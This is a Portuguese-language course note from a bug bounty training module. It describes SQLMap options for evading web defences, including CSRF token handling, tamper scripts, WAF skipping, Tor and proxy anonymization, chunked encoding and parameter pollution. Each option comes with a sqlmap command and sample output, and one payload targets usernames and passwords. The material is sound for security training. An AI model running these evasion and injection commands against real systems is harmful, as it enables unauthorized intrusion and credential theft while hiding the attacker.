---
tipo: curso
notion_id: 1c3b843c69aa815db215d1899b6f36e8
fonte_url: https://app.notion.com/p/1c3b843c69aa815db215d1899b6f36e8
titulo_original: Bypassing Web Application Protections
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- SQLMap Essentials
- SQLMap Notes
tags_originais:
- Advanced Usage
ultima_edicao_origem: '2025-03-27T17:41:19.189Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/SQLMap Essentials/SQLMap Notes/Bypassing Web Application Protections 1c3b843c69aa815db215d1899b6f36e8.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Bug Bounty Course
modulo: SQLMap Essentials
---
# Bypassing Web Application Protections

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#SQLMap Essentials|Bug Bounty Course]]

Tags: Advanced Usage
Página: 9

### Bypass de Proteções com SQLMap

Em um cenário ideal, não haverá proteções implantadas no lado do alvo, permitindo a exploração automática sem problemas. No entanto, na prática, podemos enfrentar dificuldades ao rodar ferramentas automatizadas contra um alvo protegido. SQLMap incorpora diversos mecanismos para ajudar a contornar essas proteções. Vamos explorar as principais técnicas de bypass que o SQLMap oferece:

### Bypass de Anti-CSRF Token

Um dos métodos comuns de proteção contra ferramentas automatizadas é o uso de tokens anti-CSRF (Cross-Site Request Forgery) em solicitações HTTP. Esses tokens garantem que as solicitações só sejam aceitas se forem originadas de uma interação legítima do usuário com o site.

SQLMap pode lidar com esses tokens automaticamente usando a opção `--csrf-token`. Ao fornecer o nome do parâmetro do token, o SQLMap tentará identificar e atualizar o token para cada solicitação subsequente.

**Exemplo:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/" --data="id=1&csrf-token=WfF1szMUHhiokx9AHFply5L2xAOfjRkE" --csrf-token="csrf-token"
```

```
...SNIP...
[*] starting @ 22:18:01 /2020-09-18/

POST parameter 'csrf-token' appears to hold anti-CSRF token. Do you want sqlmap to automatically update it in further requests? [y/N] y
...
```

### Bypass de Valores Únicos

Algumas aplicações web exigem valores únicos para parâmetros predefinidos, similar ao anti-CSRF, mas sem a necessidade de análise de conteúdo da página. Para contornar isso, usamos a opção `--randomize` para randomizar o valor do parâmetro.

**Exemplo:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1&rp=29125" --randomize=rp --batch -v 5 | grep URI
```

```
URI: http://www.example.com:80/?id=1&rp=99954
URI: http://www.example.com:80/?id=1&rp=87216
URI: http://www.example.com:80/?id=9030&rp=36456
...
```

### Bypass de Cálculo de Parâmetro

Se uma aplicação exige que um valor de parâmetro seja calculado com base em outro, podemos usar a opção `--eval` para fornecer um código Python que será avaliado antes do envio da solicitação.

**Exemplo:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1&h=c4ca4238a0b923820dcc509a6f75849b" --eval="import hashlib; h=hashlib.md5(id.encode()).hexdigest()" --batch -v 5 | grep URI
```

```
URI: http://www.example.com:80/?id=1&h=c4ca4238a0b923820dcc509a6f75849b
URI: http://www.example.com:80/?id=9061&h=4d7e0d72898ae7ea3593eb5ebf20c744
...
```

### Ocultação de IP

Para ocultar o IP ou se a aplicação tiver uma lista negra de IPs, podemos usar um proxy com a opção `--proxy` ou uma lista de proxies com `--proxy-file`. Também podemos usar a rede Tor para anonimização com a opção `--tor`.

**Exemplo de uso de proxy:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --proxy="socks4://177.39.187.70:33283"
```

**Exemplo de uso de Tor:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --tor --check-tor
```

### Bypass de WAF

SQLMap detecta a presença de um WAF (Web Application Firewall) e, se detectado, utiliza a biblioteca identYwaf para identificar o mecanismo de proteção. Podemos pular essa detecção com `--skip-waf`.

**Exemplo:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --skip-waf
```

### Bypass de Blacklisting de User-Agent

Se um user-agent padrão for bloqueado, podemos usar a opção `--random-agent` para mudar o user-agent para um valor aleatório de um pool de valores.

**Exemplo:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --random-agent
```

### Scripts Tamper

Os scripts Tamper são usados para modificar solicitações antes de serem enviadas ao alvo, ajudando a contornar WAFs e outras proteções. Podemos usar a opção `--tamper` para aplicar scripts tamper específicos.

**Exemplo de uso de tamper script:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --tamper=between,randomcase
```

Alguns scripts tamper notáveis incluem:

- `base64encode`: Base64-encoda todos os caracteres de um payload.
- `space2comment`: Substitui espaços com comentários.
- `plus2concat`: Substitui o operador de adição (+) por CONCAT().

### Bypass de Transfer-Encoding Chunked

Usando a opção `--chunked`, podemos dividir o corpo da solicitação POST em "chunks" para evitar a detecção de palavras-chave SQL blacklisted.

**Exemplo:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --chunked
```

### Bypass de HTTP Parameter Pollution (HPP)

Usando a técnica de HPP, podemos dividir payloads entre valores de parâmetros com o mesmo nome para contornar algumas proteções.

**Exemplo:**

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1&id=UNION&id=SELECT&id=username,password&id=FROM&id=users"
```

Esses métodos ajudam a contornar várias camadas de proteção e podem ser ajustados conforme necessário para o alvo específico.
